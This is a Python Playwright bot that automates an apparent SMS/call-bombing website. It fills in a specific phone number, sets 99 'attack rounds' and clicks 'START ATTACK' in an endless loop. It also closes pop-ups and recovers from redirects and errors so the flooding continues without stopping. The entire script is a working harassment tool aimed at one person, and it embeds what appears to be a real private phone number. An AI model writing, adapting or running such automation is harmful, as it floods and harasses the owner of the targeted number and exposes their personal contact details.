import time
from playwright.sync_api import sync_playwright

URL = "https://sabuj-bomb.vercel.app"
TARGET_HOST = "sabuj-bomb.vercel.app"
PHONE_NUMBER = "01834506151"
ATTACK_ROUNDS = "99"

BROWSER_ARGS = [
    "--no-sandbox",
    "--disable-dev-shm-usage",
    "--disable-gpu",
    "--no-zygote",
]


def close_extra_pages_and_return(context, main_page):
    for pg in list(context.pages):
        if pg != main_page:
            try:
                pg.close()
            except Exception:
                pass

    current_url = main_page.url or ""
    if TARGET_HOST not in current_url:
        print(f"Redirected to external URL: {current_url} -> going back...", flush=True)
        try:
            main_page.go_back(wait_until="domcontentloaded", timeout=8000)
        except Exception:
            pass

        if TARGET_HOST not in (main_page.url or ""):
            main_page.goto(URL, wait_until="domcontentloaded", timeout=30000)


def apply_lightweight_routing(context):
    def handle_route(route):
        req_type = route.request.resource_type
        if req_type in ("image", "media"):
            route.abort()
        else:
            route.continue_()

    context.route("**/*", handle_route)


def clear_and_fill(page, field, value):
    field.scroll_into_view_if_needed(timeout=5000)
    field.click(timeout=5000)
    try:
        field.fill("", timeout=3000)
    except Exception:
        pass
    page.keyboard.press("Control+A")
    page.keyboard.press("Backspace")
    try:
        field.fill(value, timeout=5000)
    except Exception:
        page.keyboard.type(value, delay=20)

    try:
        if field.input_value(timeout=2000) != value:
            field.evaluate(
                """(el, val) => {
                    el.focus();
                    const proto = el.tagName === 'TEXTAREA'
                        ? window.HTMLTextAreaElement.prototype
                        : window.HTMLInputElement.prototype;
                    const setter = Object.getOwnPropertyDescriptor(proto, 'value')?.set;
                    if (setter) {
                        setter.call(el, val);
                    } else {
                        el.value = val;
                    }
                    el.dispatchEvent(new Event('input', { bubbles: true }));
                    el.dispatchEvent(new Event('change', { bubbles: true }));
                }""",
                value,
            )
    except Exception:
        pass


def get_input_locator(page):
    loc = page.locator("input:visible, textarea:visible, [role='textbox']:visible")
    if loc.count() == 0:
        loc = page.locator("input, textarea, [role='textbox']")
    return loc


def run_step(context, main_page):
    print(f"Opening URL: {URL}", flush=True)
    main_page.goto(URL, wait_until="domcontentloaded", timeout=30000)
    print("Current URL:", main_page.url, flush=True)

    first_btn = main_page.get_by_text("আক্রমণ শুরু করো", exact=False)
    if first_btn.count() > 0:
        first_btn.first.click(timeout=10000)
    else:
        main_page.locator("button:visible").first.click(timeout=10000)
    print("Clicked 'আক্রমণ শুরু করো'.", flush=True)

    main_page.wait_for_timeout(1200)
    close_extra_pages_and_return(context, main_page)

    inputs = get_input_locator(main_page)
    inputs.first.wait_for(state="visible", timeout=10000)

    clear_and_fill(main_page, inputs.nth(0), PHONE_NUMBER)
    print(f"Filled phone number: {PHONE_NUMBER}", flush=True)

    if inputs.count() > 1:
        clear_and_fill(main_page, inputs.nth(1), ATTACK_ROUNDS)
        print(f"Filled attack rounds: {ATTACK_ROUNDS}", flush=True)

    start_btn = main_page.get_by_text("START ATTACK", exact=False)
    if start_btn.count() > 0:
        start_btn.first.click(timeout=10000)
    else:
        main_page.locator("button:visible").last.click(timeout=10000)
    print("Clicked START ATTACK button.", flush=True)


def create_session(p):
    browser = p.chromium.launch(headless=True, args=BROWSER_ARGS)
    context = browser.new_context(viewport={"width": 390, "height": 844})
    apply_lightweight_routing(context)
    page = context.new_page()
    page.set_default_timeout(15000)
    return browser, context, page


def close_session(browser, context):
    for obj in (context, browser):
        if obj is not None:
            try:
                obj.close()
            except Exception:
                pass


def main():
    print("BOT STARTED", flush=True)
    print("Single-session continuous loop initialized", flush=True)

    while True:
        browser = None
        context = None
        try:
            with sync_playwright() as p:
                browser, context, page = create_session(p)
                print("Playwright session ready.", flush=True)
                while True:
                    run_step(context, page)
        except Exception as e:
            print(f"ERROR: {e}", flush=True)
            close_session(browser, context)
            time.sleep(1)


if __name__ == "__main__":
    main()
